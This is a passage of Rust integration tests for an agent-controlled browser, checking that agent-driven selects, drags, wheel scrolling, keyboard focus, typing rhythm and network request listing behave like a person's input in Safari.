        json!({"page": p, "target": {"selector": "#other"}}),
    );
    let seen: Vec<Value> = events(&mut app, &p).split_off(before);
    let kinds: Vec<&str> = seen
        .iter()
        .filter(|e| e["on"] == "other" && e["type"] != "pointermove")
        .map(|e| e["type"].as_str().unwrap())
        .collect();
    // After a pick, as in Safari: no `pointerdown`, then the release and the click as ever.
    assert_eq!(
        kinds,
        ["mousedown", "pointerup", "mouseup", "click"],
        "{seen:?}"
    );
    // A list shown open: its option's row clicked, as a person's click gives it (the press on the option, the list's
    // focus, the release, `input`, `change`, the click), after the list turned under the wheel to show a row out of
    // sight; a list that takes many takes a plain click's one.
    for (list, label, wheel) in [
        ("box", "Fig", true),
        ("box", "Banana", true),
        ("multi", "Four", false),
    ] {
        let before = events(&mut app, &p).len();
        let r = a.ok(
            "act.select",
            json!({"page": p, "target": {"selector": format!("#{list}")}, "label": label}),
        );
        assert_eq!(r["trusted"], true, "{list} {label}: {r}");
        let seen: Vec<Value> = events(&mut app, &p).split_off(before);
        assert!(seen.iter().all(|e| e["trusted"] == true), "{seen:?}");
        let kinds: Vec<String> = seen
            .iter()
            .filter(|e| !matches!(e["type"].as_str(), Some("pointermove" | "wheel")))
            .map(|e| {
                format!(
                    "{}:{}",
                    e["type"].as_str().unwrap(),
                    e["on"].as_str().unwrap_or("")
                )
            })
            .collect();
        for want in [
            "mousedown:OPTION".to_string(),
            "mouseup:OPTION".to_string(),
            format!("input:{list}"),
            format!("change:{list}"),
            "click:OPTION".to_string(),
        ] {
            assert!(kinds.contains(&want), "{list} {label}: {want} in {kinds:?}");
        }
        if wheel && label == "Fig" {
            assert!(
                seen.iter()
                    .any(|e| e["type"] == "wheel" && (e["on"] == list || e["on"] == "OPTION")),
                "the list turned under the wheel: {seen:?}"
            );
        }
        let chosen = app.call(Command::Eval {
            tab: Some(tab_of(&p)),
            js: format!("[...document.getElementById('{list}').selectedOptions].map((o) => o.text).join(',')"),
        });
        assert_eq!(chosen, label, "{list}");
    }

    // A press on the list that isn't a pick (`act.click`) is refused before any menu (the hook would close one
    // unchanged anyway): the list stays as it was.
    let was = value(&mut app, &p);
    assert_eq!(
        a.call(
            "act.click",
            json!({"page": p, "target": {"selector": "#fruit"}})
        ),
        Err("not_actionable".into())
    );
    assert_eq!(value(&mut app, &p), was);
    // A disabled option isn't picked from the menu (it can't be): whatever the fallback does, nothing hangs.
    let _ = a.call(
        "act.select",
        json!({"page": p, "target": {"selector": "#fruit"}, "label": "Kiwi gone"}),
    );

    // While a pick waits out a person's time over the menu: the user types in their own tab, another agent clicks.
    let human = tab_id(&app.active_tab());
    app.call(Command::ClickPage {
        selector: "#notes".into(),
        modifiers: None,
    });
    let path = app.profile().to_path_buf();
    let slow = a.ok("page.open", json!({"url": fx.url("/select")}))["page"].clone();
    let picking = {
        let (path, slow) = (path.clone(), slow.clone());
        std::thread::spawn(move || {
            let mut s = Agent::connect(&path);
            s.ok(
                "hello",
                json!({"protocol": "0.1", "token": "picker", "pace": "person"}),
            );
            s.call(
                "act.select",
                json!({"page": slow, "target": {"selector": "#fruit"}, "label": "Kumquat"}),
            )
        })
    };
    let t = Instant::now();
    while !events(&mut app, &slow)
        .iter()
        .any(|e| e["type"] == "mousedown")
    {
        assert!(
            t.elapsed() < Duration::from_secs(10),
            "the slow pick never pressed"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    for _ in 0..3 {
        app.call(Command::Key {
            key: "x".into(),
            modifiers: String::new(),
            key_code: Some(7),
        });
    }
    let mut b = Agent::connect(&path);
    b.ok("hello", json!({"protocol": "0.1", "token": "other"}));
    let q = b.ok("page.open", json!({"url": fx.url("/select")}))["page"].clone();
    let t = Instant::now();
    b.ok(
        "act.click",
        json!({"page": q, "target": {"selector": "#other"}}),
    );
    assert!(
        t.elapsed() < Duration::from_secs(3),
        "another agent waited {:?}",
        t.elapsed()
    );
    picking.join().unwrap().expect("the slow pick");
    assert_eq!(value(&mut app, &slow), "Kumquat");
    let typed = app.call(Command::Eval {
        tab: Some(human),
        js: "document.getElementById('notes').value".into(),
    });
    assert_eq!(typed, "xxx", "the user's typing during a pick");

    // A page closed under a pick: the pick ends with an error, and the browser goes on answering.
    let doomed = a.ok("page.open", json!({"url": fx.url("/select")}))["page"].clone();
    let closing = {
        let (path, doomed) = (path.clone(), doomed.clone());
        std::thread::spawn(move || {
            let mut s = Agent::connect(&path);
            s.ok(
                "hello",
                json!({"protocol": "0.1", "token": "picker", "pace": "person"}),
            );
            s.call(
                "act.select",
                json!({"page": doomed, "target": {"selector": "#fruit"}, "label": "Kale"}),
            )
        })
    };
    let t = Instant::now();
    while !events(&mut app, &doomed)
        .iter()
        .any(|e| e["type"] == "mousedown")
    {
        assert!(
            t.elapsed() < Duration::from_secs(10),
            "the doomed pick never pressed"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    a.ok("page.close", json!({"page": doomed}));
    let _ = closing.join().unwrap();
    assert!(app.state()["windows"].is_array());
    a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#other"}}),
    );
    app.quit();
}

/// IT-399 (D-44): HTML5 drags as a hand makes them. The drag the page starts is run by the browser, not the system:
/// every drag event is trusted, the page gets no `mouseup` or `click` while the drag lasts, the drop reads all the
/// data the page set (text, a URL, HTML, a type of its own) from a pasteboard of the drag's own, and the shared drag
/// pasteboard keeps nothing of it. A link, a picture and selected words drag the same way.
#[test]
#[ignore]
fn it399_html5_drags_as_a_hand_makes_them() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let tab_of = |p: &Value| -> u64 {
        p.as_str()
            .unwrap()
            .rsplit('.')
            .next()
            .unwrap()
            .parse()
            .unwrap()
    };
    let eval = |app: &mut App, p: &Value, js: &str| -> String {
        app.call(Command::Eval {
            tab: Some(tab_of(p)),
            js: js.into(),
        })
        .as_str()
        .unwrap_or_default()
        .to_string()
    };
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "dragger"}));
    let p = a.ok("page.open", json!({"url": fx.url("/dnd")}))["page"].clone();
    let drag = |a: &mut Agent, from: &str| -> Value {
        a.ok(
            "act.drag",
            json!({"page": p, "target": {"selector": from}, "to": {"selector": "#zone"}}),
        )
    };
    let r = drag(&mut a, "#src");
    assert_eq!(r["trusted"], true, "{r}");
    let got: Value =
        serde_json::from_str(&eval(&mut app, &p, "JSON.stringify(window.__got || null)")).unwrap();
    assert_eq!(got["text/plain"], "plain-1", "{got}");
    assert_eq!(got["text/uri-list"], "https://example.test/u", "{got}");
    assert!(
        got["text/html"]
            .as_str()
            .is_some_and(|h| h.contains("bold-1")),
        "{got}"
    );
    assert_eq!(got["application/x-custom"], "custom-1", "{got}");
    let ev: Vec<Value> =
        serde_json::from_str(&eval(&mut app, &p, "JSON.stringify(window.__ev)")).unwrap();
    assert!(ev.iter().all(|e| e["trusted"] == true), "untrusted: {ev:?}");
    let first = |t: &str| ev.iter().position(|e| e["type"] == t);
    let start = first("dragstart").expect("dragstart");
    for want in ["dragenter", "dragover", "drop", "dragend"] {
        assert!(first(want).is_some_and(|i| i > start), "{want}: {ev:?}");
    }
    assert_eq!(
        ev.iter().find(|e| e["type"] == "drop").unwrap()["on"],
        "zone"
    );
    assert_eq!(
        ev.iter().find(|e| e["type"] == "dragend").unwrap()["on"],
        "src"
    );
    // No release while the drag lasts; after it, the release reaches the drop target as Safari often hands it on
    // (`pointerup`, `mouseup`, no click).
    let end = first("dragend").unwrap();
    assert!(
        !ev[start..end]
            .iter()
            .any(|e| e["type"] == "mouseup" || e["type"] == "click"),
        "a drag takes the release: {ev:?}"
    );
    assert!(
        !ev[end..].iter().any(|e| e["type"] == "click"),
        "no click after a drag: {ev:?}"
    );
    let shared = app.call(Command::DragPasteboardTypes).to_string();
    assert!(
        !shared.contains("x-custom") && !shared.contains("public.utf8-plain-text"),
        "the shared drag pasteboard keeps the agent's drag: {shared}"
    );

    // A link, a picture, selected words.
    eval(&mut app, &p, "window.__got = null; 'ok'");
    drag(&mut a, "#lnk");
    let got = eval(&mut app, &p, "JSON.stringify(window.__got)");
    assert!(got.contains("example.test/linked"), "link: {got}");
    eval(&mut app, &p, "window.__got = null; 'ok'");
    drag(&mut a, "#pic");
    let got = eval(&mut app, &p, "JSON.stringify(window.__got)");
    // What a person's drag of a picture carries in Safari: the picture as a file, its address, its HTML.
    let pic: Value = serde_json::from_str(&got).unwrap();
    assert_eq!(pic["Files"], 1, "picture: {got}");
    assert!(
        pic["text/uri-list"]
            .as_str()
            .is_some_and(|u| u.starts_with("data:image/svg")),
        "{got}"
    );
    assert!(
        pic["text/html"]
            .as_str()
            .is_some_and(|h| h.contains("<img")),
        "{got}"
    );
    eval(
        &mut app,
        &p,
        "window.__got = null; const r = document.createRange(); r.selectNodeContents(document.getElementById('words')); \
         getSelection().removeAllRanges(); getSelection().addRange(r); 'ok'",
    );
    drag(&mut a, "#words");
    let got = eval(&mut app, &p, "JSON.stringify(window.__got)");
    assert!(got.contains("quiet blue river"), "words: {got}");

    // A page slow to start its drag (its `dragstart` busy 400 ms): the way on waits for it, and the drag is ours.
    eval(&mut app, &p, "window.__got = null; 'ok'");
    let r = drag(&mut a, "#slow");
    assert_eq!(r["trusted"], true, "{r}");
    let got = eval(&mut app, &p, "JSON.stringify(window.__got)");
    assert!(got.contains("slow-1"), "slow: {got}");
    // One busy 1.6 s at its start: run here once it comes (the hand waits over the drop while the page is busy), or
    // ended and dragged from script; never handed to the system, whose drag would follow the user's pointer.
    eval(&mut app, &p, "window.__got = null; 'ok'");
    drag(&mut a, "#late");
    let got = eval(&mut app, &p, "JSON.stringify(window.__got)");
    assert!(got.contains("late-1"), "late: {got}");
    let shared = app.call(Command::DragPasteboardTypes).to_string();
    assert!(
        !shared.contains("public.utf8-plain-text"),
        "the late drag's data left on the shared pasteboard: {shared}"
    );
    let t = Instant::now();
    a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#after"}}),
    );
    assert!(t.elapsed() < Duration::from_secs(5), "{:?}", t.elapsed());
    // A drag no one asked for (the page makes an element draggable as it is pressed, during a pointer drag): ended
    // with no drop, never the system's; the page hears its end, the shared pasteboard keeps nothing.
    eval(&mut app, &p, "window.__ev = []; 'ok'");
    let _ = a.call(
        "act.drag",
        json!({"page": p, "target": {"selector": "#sneaky"}, "to": {"selector": "#zone"}}),
    );
    let ev = eval(
        &mut app,
        &p,
        "JSON.stringify(window.__ev.filter((e) => e.on === 'sneaky' && e.type.startsWith('drag') && e.type !== 'drag').map((e) => e.type + ':' + e.trusted))",
    );
    assert!(
        ev.contains("dragstart:true") && ev.contains("dragend:true"),
        "{ev}"
    );
    let shared = app.call(Command::DragPasteboardTypes).to_string();
    assert!(!shared.contains("public.utf8-plain-text"), "{shared}");

    // The drop sees the operations the system would offer for a drag within the browser (WebKit's own answer as the
    // drag's source: copy and move), not every operation.
    let _ = a.call(
        "act.drag",
        json!({"page": p, "target": {"selector": "#mover"}, "to": {"selector": "#copyzone"}}),
    );
    assert_eq!(eval(&mut app, &p, "String(window.__allowed)"), "copyMove");

    // A card whose page turns its drag down and drags by the pointer: the hand's press, way and release were the
    // drag (trusted), and nothing is dragged a second time from script.
    let r = a.ok(
        "act.drag",
        json!({"page": p, "target": {"selector": "#card"}, "to": {"selector": "#cardzone"}}),
    );
    assert_eq!(r["trusted"], true, "{r}");
    let carried: Value = serde_json::from_str(&eval(
        &mut app,
        &p,
        "JSON.stringify(window.__carried || null)",
    ))
    .unwrap();
    assert_eq!(carried, json!({"to": "cardzone", "trusted": true}));

    // The next click is an ordinary one.
    eval(&mut app, &p, "window.__ev = []; 'ok'");
    a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#after"}}),
    );
    let ev = eval(
        &mut app,
        &p,
        "JSON.stringify(window.__ev.filter((e) => e.on === 'after').map((e) => e.type))",
    );
    assert!(
        ev.contains("\"pointerdown\"") && ev.contains("\"mousedown\"") && ev.contains("\"click\""),
        "{ev}"
    );
    app.quit();
}

/// IT-400 (D-44): a target out of sight comes into view under the wheel, as a hand brings it: the page first, until
/// the box it is in shows, then that box; sideways for a strip. Every wheel event is trusted and lands over what has
/// to scroll, and the target is pressed where it then is. A box that doesn't clip (an inline one) hides nothing, and
/// a one-pixel box is still pressed.
#[test]
#[ignore]
fn it400_out_of_sight_comes_by_the_wheel() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let tab_of = |p: &Value| -> u64 {
        p.as_str()
            .unwrap()
            .rsplit('.')
            .next()
            .unwrap()
            .parse()
            .unwrap()
    };
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "scroller"}));
    let p = a.ok("page.open", json!({"url": fx.url("/nested")}))["page"].clone();
    let events = |app: &mut App| -> Vec<Value> {
        let raw = app.call(Command::Eval {
            tab: Some(tab_of(&p)),
            js: "JSON.stringify(window.__ev.splice(0))".into(),
        });
        serde_json::from_str(raw.as_str().unwrap_or("[]")).unwrap_or_default()
    };
    // A box of none of its own clips nothing; a one-pixel box hidden by its clip is pressed through its label.
    a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#inside"}}),
    );
    assert!(
        events(&mut app)
            .iter()
            .any(|e| e["type"] == "click" && e["on"] == "inside"),
        "inside an inline box"
    );
    a.ok(
        "act.check",
        json!({"page": p, "target": {"selector": "#tiny"}}),
    );
    assert_eq!(
        app.call(Command::Eval {
            tab: Some(tab_of(&p)),
            js: "String(document.getElementById('tiny').checked)".into(),
        }),
        "true"
    );
    events(&mut app);
    let r = a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#deep"}}),
    );
    assert_eq!(r["trusted"], true, "{r}");
    let ev = events(&mut app);
    assert!(ev.iter().all(|e| e["trusted"] == true), "{ev:?}");
    assert!(
        ev.iter().any(|e| e["type"] == "click" && e["on"] == "deep"),
        "{ev:?}"
    );
    let page_dy: f64 = ev
        .iter()
        .filter(|e| e["box"] == "page")
        .filter_map(|e| e["dy"].as_f64())
        .sum();
    let box_dy: f64 = ev
        .iter()
        .filter(|e| e["box"] == "outer")
        .filter_map(|e| e["dy"].as_f64())
        .sum();
    assert!(page_dy > 200.0, "the page turned down first: {ev:?}");
    assert!(box_dy > 100.0, "then the box: {ev:?}");
    let first_box = ev.iter().position(|e| e["box"] == "outer").unwrap();
    assert!(
        ev[..first_box].iter().any(|e| e["box"] == "page"),
        "the page before the box: {ev:?}"
    );

    let r = a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#far"}}),
    );
    assert_eq!(r["trusted"], true, "{r}");
    let ev = events(&mut app);
    assert!(ev.iter().all(|e| e["trusted"] == true), "{ev:?}");
    assert!(
        ev.iter().any(|e| e["type"] == "click" && e["on"] == "far"),
        "{ev:?}"
    );
    let strip_dx: f64 = ev
        .iter()
        .filter(|e| e["box"] == "strip")
        .filter_map(|e| e["dx"].as_f64())
        .sum();
    assert!(strip_dx > 300.0, "the strip turned sideways: {ev:?}");
    // A frame of another site below the fold, its button far down its own document; and a frame taller than the
    // viewport that doesn't scroll on its own, its button below the fold: the page turns until the button shows
    // (and the frame, where it scrolls), and the press lands.
    for (path, frame_turns) in [
        ("/frames/far", true),
        ("/frames/tall", false),
        ("/frames/huge", false),
        ("/frames/wide", false),
    ] {
        let q = a.ok("page.open", json!({"url": fx.url(path)}))["page"].clone();
        let deep = |v: &Value| -> Option<Value> {
            v["nodes"]
                .as_array()
                .unwrap()
                .iter()
                .find(|n| n["name"] == "Deep inside" && !n["frame"].is_null())
                .cloned()
        };
        let deadline = Instant::now() + Duration::from_secs(8);
        let mut view = a.ok("tree.view", json!({"page": q}));
        while deep(&view).is_none() && Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(150));
            view = a.ok("tree.view", json!({"page": q}));
        }
        let button = deep(&view).expect("the frame's button in the view");
        let t = Instant::now();
        let r = a.ok(
            "act.click",
            json!({"page": q, "target": {"ref": button["ref"]}}),
        );
        assert_eq!(r["trusted"], true, "{path}: {r}");
        assert!(
            t.elapsed() < Duration::from_secs(8),
            "{path}: {:?}",
            t.elapsed()
        );
        let status = |a: &mut Agent| -> String {
            a.ok("tree.view", json!({"page": q}))["nodes"]
                .as_array()
                .unwrap()
                .iter()
                .find(|n| n["role"] == "alert" && !n["frame"].is_null())
                .map(|n| n["name"].as_str().unwrap_or_default().to_string())
                .unwrap_or_default()
        };
        let deadline = Instant::now() + Duration::from_secs(5);
        let mut got = status(&mut a);
        while !got.starts_with("pressed") && Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(150));
            got = status(&mut a);
        }
        let inner: u32 = got
            .strip_prefix("pressed:true:")
            .and_then(|n| n.parse().ok())
            .unwrap_or_else(|| panic!("the frame's button pressed, trusted: {got}"));
        assert!(
            !frame_turns || inner > 0,
            "the frame turned by the wheel: {got}"
        );
        let top = app.call(Command::Eval {
            tab: Some(tab_of(&q)),
            js: "String(topWheels) + '/' + scrollY + '/' + (window.maxStep === undefined ? 0 : maxStep)".into(),
        });
        let top = top.as_str().unwrap_or_default().to_string();
        let parts: Vec<f64> = top.split('/').map(|n| n.parse().unwrap()).collect();
        assert!(
            parts[0] > 0.0 && parts[1] > 200.0,
            "{path}: the page turned by the wheel to the frame: {top}"
        );
        // By the wheel, not in one jump from script (the huge frame for its first strokes only; the full-width one
        // leaves no place where the page itself takes the wheel).
        if path == "/frames/tall" {
            assert!(parts[2] <= 400.0, "{path}: the page jumped: {top}");
        }
    }
    app.quit();
}

/// IT-402 (D-44): the keyboard as Safari gives it. A page an agent opens (as an address typed in) has none at its
/// first script and has it once loaded, with no click; a tab a page opens has it from its first script on.
#[test]
#[ignore]
fn it402_the_keyboard_comes_as_in_safari() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "focus"}));
    let eval = |app: &mut App, p: &Value, js: &str| -> String {
        app.call(Command::Eval {
            tab: Some(page_tab(p)),
            js: js.into(),
        })
        .as_str()
        .unwrap_or_default()
        .to_string()
    };
    let p = a.ok("page.open", json!({"url": fx.url("/focus")}))["page"].clone();
    assert_eq!(
        eval(&mut app, &p, "String(window.__early)"),
        "false",
        "none at the first script"
    );
    let start = Instant::now();
    while eval(&mut app, &p, "String(document.hasFocus())") != "true" {
        assert!(
            start.elapsed() < Duration::from_secs(3),
            "loaded, it has the keyboard"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    // An address given to a page that has the keyboard: as one typed into the field, the new document starts without
    // it and gets it once ready.
    a.ok(
        "page.navigate",
        json!({"page": p, "url": fx.url("/focus?nav=1")}),
    );
    assert_eq!(
        eval(&mut app, &p, "String(window.__early)"),
        "false",
        "an address given: none at the first script"
    );
    let start = Instant::now();
    while eval(&mut app, &p, "String(document.hasFocus())") != "true" {
        assert!(
            start.elapsed() < Duration::from_secs(3),
            "then the keyboard"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    // A page whose load doesn't end (a picture that takes long): the keyboard comes once its document is parsed.
    let h = a.ok("page.open", json!({"url": fx.url("/focus?hang=1")}))["page"].clone();
    assert_eq!(eval(&mut app, &h, "String(window.__early)"), "false");
    let start = Instant::now();
    while eval(&mut app, &h, "String(document.hasFocus())") != "true" {
        assert!(
            start.elapsed() < Duration::from_secs(3),
            "a page still loading has the keyboard once parsed"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    a.ok("page.close", json!({"page": h}));
    // A link followed in the same tab: the page keeps the keyboard, from its next document's first script on.
    a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#same"}}),
    );
    let start = Instant::now();
    while !eval(&mut app, &p, "location.search").contains("same=1") {
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "the link is followed"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    let start = Instant::now();
    while eval(&mut app, &p, "String(window.__early)") == "undefined" {
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "the next document runs"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    assert_eq!(
        eval(&mut app, &p, "String(window.__early)"),
        "true",
        "a link followed keeps the keyboard"
    );
    a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#open"}}),
    );
    let start = Instant::now();
    let opened = loop {
        let pages = a.ok("page.list", json!({}))["pages"].clone();
        if let Some(o) = pages
            .as_array()
            .unwrap()
            .iter()
            .find(|x| x["url"].as_str().is_some_and(|u| u.contains("opened=1")))
        {
            break o["page"].clone();
        }
        assert!(start.elapsed() < Duration::from_secs(5), "{pages}");
        std::thread::sleep(Duration::from_millis(50));
    };
    let start = Instant::now();
    while eval(&mut app, &opened, "String(window.__early)") == "undefined" {
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "the opened tab loads"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
    // From its start as a rule (the release build's conformance runs: at the first script); the tab joins its stage
    // on the turn after WebKit's call, so under a heavy load its first script can run a moment before.
    let start = Instant::now();
    while eval(&mut app, &opened, "String(document.hasFocus())") != "true" {
        assert!(
            start.elapsed() < Duration::from_millis(500),
            "a tab a page opens has the keyboard from its start"
        );
        std::thread::sleep(Duration::from_millis(10));
    }
    app.quit();
}

/// IT-404 (D-44): keys at a quick typist's rhythm. About one key in eight is still down as the next goes down (a
/// letter into a space or into the next letter), never from a space, two at most; keys are held a person's time and
/// the gaps between them are uneven; the text comes out exact. Shift goes down a moment before its capital, after the
/// last key came up, and comes up before the next key; a capital whose Shift came up first comes up as its small
/// letter, as from a keyboard. Into a code's boxes that move on as a key comes up, no key overlaps and no digit is
/// lost.
#[test]
#[ignore]
fn it404_keys_at_a_typists_rhythm() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "keys"}));
    let p = a.ok("page.open", json!({"url": fx.url("/rollover")}))["page"].clone();
    let eval = |app: &mut App, js: &str| -> String {
        app.call(Command::Eval {
            tab: Some(page_tab(&p)),
            js: js.into(),
        })
        .as_str()
        .unwrap_or_default()
        .to_string()
    };
    type Keys = Vec<(String, String, f64, String, bool)>;
    let modifier = |code: &str| {
        ["Shift", "Alt", "Meta", "Control"]
            .iter()
            .any(|m| code.starts_with(m))
    };
    let sentence = "the quick brown fox jumps over a lazy dog";
    let text = format!("{sentence} {sentence}");
    let started = Instant::now();
    a.ok(
        "act.type",
        json!({"page": p, "target": {"selector": "#text"}, "text": text}),
    );
    let took = started.elapsed();
    assert_eq!(
        eval(&mut app, "document.getElementById('text').value"),
        text
    );
    let keys: Keys = serde_json::from_str(&eval(&mut app, "JSON.stringify(__keys)")).unwrap();
    let (mut holds, mut overlaps, mut from_space, mut most) = (Vec::new(), 0, 0, 0);
    let mut downs: Vec<f64> = Vec::new();
    let mut down: Vec<(String, f64)> = Vec::new();
    for (kind, code, t, _, _) in keys.iter().filter(|k| !modifier(&k.1)) {
        if kind == "keydown" {
            if let Some((earlier, _)) = down.last() {
                overlaps += 1;
                if earlier == "Space" {
                    from_space += 1;
                }
            }
            down.push((code.clone(), *t));
            most = most.max(down.len());
            downs.push(*t);
        } else if let Some(i) = down.iter().position(|(c, _)| c == code) {
            holds.push(t - down.remove(i).1);
        }
    }
    holds.sort_by(f64::total_cmp);
    let median = holds[holds.len() / 2];
    let mut gaps: Vec<f64> = downs.windows(2).map(|w| w[1] - w[0]).collect();
    gaps.sort_by(f64::total_cmp);
    let spread = gaps[gaps.len() * 9 / 10] / gaps[gaps.len() / 10];
    eprintln!(
        "IT-404: {} keys in {took:?}, hold median {median:.0} ms, {overlaps} went down before the last came up, \
         gaps p90/p10 {spread:.2}",
        holds.len()
    );
    assert_eq!(holds.len(), text.len(), "every key down and up: {keys:?}");
    assert!((55.0..=100.0).contains(&median), "hold median {median}");
    assert!(
        (1..=30).contains(&overlaps),
        "{overlaps} overlaps: {keys:?}"
    );
    assert_eq!(from_space, 0, "a space never rolls into the next key");
    assert!(most <= 2, "{most} keys down at once");
    assert!(
        spread >= 1.6,
        "gaps as even as a machine's: p90/p10 {spread}"
    );
    // Capitals: Shift a moment before, up before the next key; the capital's own key-up as the keys held say.
    eval(&mut app, "window.__keys = []; ''");
    let names = "Alex Doe Alex Doe Alex Doe Alex Doe";
    a.ok(
        "act.type",
        json!({"page": p, "target": {"selector": "#text"}, "text": names, "clear": true}),
    );
    assert_eq!(
        eval(&mut app, "document.getElementById('text').value"),
        names
    );
    let keys: Keys = serde_json::from_str(&eval(&mut app, "JSON.stringify(__keys)")).unwrap();
    let mut capitals = 0;
    for (i, (kind, code, t, key, shift)) in keys.iter().enumerate() {
        if kind != "keydown" || !(code == "KeyA" || code == "KeyD") || !shift || key.len() != 1 {
            continue;
        }
        capitals += 1;
        let shift_down = keys[..i]
            .iter()
            .rposition(|k| k.0 == "keydown" && k.1 == "ShiftLeft")
            .expect("Shift went down first");
        let lead = t - keys[shift_down].2;
        assert!(
            (60.0..=500.0).contains(&lead),
            "Shift {lead} ms ahead of {key}"
        );
        if let Some(last_up) = keys[..shift_down]
            .iter()
            .rfind(|k| k.0 == "keyup" && !modifier(&k.1))
        {
            assert!(
                keys[shift_down].2 - last_up.2 >= 10.0,
                "Shift went down {} ms after the last key came up",
                keys[shift_down].2 - last_up.2
            );
        }
        let shift_up = i + keys[i..]
            .iter()
            .position(|k| k.0 == "keyup" && k.1 == "ShiftLeft")
            .expect("Shift came up");
        assert!(
            keys[shift_up].2 - t >= 10.0,
            "Shift up too soon after {key}"
        );
        if let Some(next) = keys[i + 1..]
            .iter()
            .position(|k| k.0 == "keydown" && !modifier(&k.1))
        {
            assert!(shift_up < i + 1 + next, "Shift still down at the next key");
        }
        let own_up = i + keys[i..]
            .iter()
            .position(|k| k.0 == "keyup" && &k.1 == code)
            .expect("the capital came up");
        let (_, _, _, up_key, up_shift) = &keys[own_up];
        if shift_up < own_up {
            assert_eq!(
                (up_key.as_str(), *up_shift),
                (key.to_lowercase().as_str(), false),
                "with Shift up first, its key comes up as the small letter"
            );
        } else {
            assert_eq!((up_key, *up_shift), (key, true));
        }
    }
    assert_eq!(capitals, 8, "{keys:?}");
    // A code's boxes: each digit in its box.
    a.ok(
        "act.type",
        json!({"page": p, "target": {"selector": "#c1"}, "text": "4821"}),
    );
    let code = eval(
        &mut app,
        "[1, 2, 3, 4].map((i) => document.getElementById('c' + i).value).join('')",
    );
    assert_eq!(code, "4821");
    app.quit();
}

/// IT-405 (D-47): a watched page's request is listed once it has finished, its body following when it comes (a page
/// process that answers late, or is gone: a request sent as the page left): the action that sent it lists it, and
/// nothing waits for the body. The test build's frontend takes 2 s to fetch each body.
#[test]
#[ignore]
fn it405_requests_are_listed_before_their_bodies() {
    use serde_json::json;
    let fx = Fixtures::start();
    let profile = tempfile::tempdir().unwrap();
    std::fs::write(profile.path().join("network-contents"), b"").unwrap();
    let mut app = App::launch_env_in(
        profile,
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_TEST_BODY_DELAY_MS", "2000")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "late"}));
    a.ok("net.config", json!({"bodies": true}));
    let p = a.ok("page.open", json!({"url": fx.url("/page?title=Late")}))["page"].clone();
    assert_eq!(a.ok("net.watch", json!({"page": p}))["watching"], true);
    let eval = |app: &mut App, js: &str| {
        app.call(Command::Eval {
            tab: Some(page_tab(&p)),
            js: js.into(),
        })
    };
    // Listed at once, its body later.
    eval(&mut app, "fetch('/net/api/ping?late=1'); 'ok'");
    let start = Instant::now();
    let found = loop {
        let list = a.ok(
            "net.list",
            json!({"page": p, "url": "/net/api/ping?late=1"}),
        );
        if let Some(e) = list["exchanges"].as_array().and_then(|x| x.first()) {
            break e.clone();
        }
        assert!(
            start.elapsed() < Duration::from_millis(1000),
            "not listed before its body: {list}"
        );
        std::thread::sleep(Duration::from_millis(50));
    };
    assert_eq!(found["status"], 200, "{found}");
    std::thread::sleep(Duration::from_millis(2600));
    a.ok("net.list", json!({"page": p}));
    let full = a.ok("net.get", json!({"id": found["id"]}));
    assert!(
        full["response_body"]["text"]
            .as_str()
            .is_some_and(|t| t.starts_with("GET /net/api/ping")),
        "the body came after: {full}"
    );
    // A body that can't be kept (a picture's bytes) is said once it is known: nothing waits for it after.
    eval(&mut app, "fetch('/swatch.png'); 'ok'");
    let start = Instant::now();
    let pic = loop {
        let list = a.ok("net.list", json!({"page": p, "url": "/swatch.png"}));
        if let Some(e) = list["exchanges"].as_array().and_then(|x| x.first()) {
            break e.clone();
        }
        assert!(start.elapsed() < Duration::from_secs(2), "{list}");
        std::thread::sleep(Duration::from_millis(50));
    };
    std::thread::sleep(Duration::from_millis(2600));
    a.ok("net.list", json!({"page": p}));
    for _ in 0..2 {
        let t = Instant::now();
        a.ok("net.get", json!({"id": pic["id"]}));
        assert!(
            t.elapsed() < Duration::from_millis(400),
            "waited for a body that won't come: {:?}",
            t.elapsed()
        );
    }
    // The action that sent it lists it, without waiting for the body.
    eval(
        &mut app,
        "const b = document.createElement('button'); b.id = 'go'; b.textContent = 'Go'; \
         b.onclick = () => fetch('/net/api/ping?act=1'); document.body.append(b); 'ok'",
    );
    let started = Instant::now();
    let r = a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#go"}}),
    );
    assert!(
        r["effects"]["requests"]
            .to_string()
            .contains("/net/api/ping?act=1 200"),
        "{r}"
    );
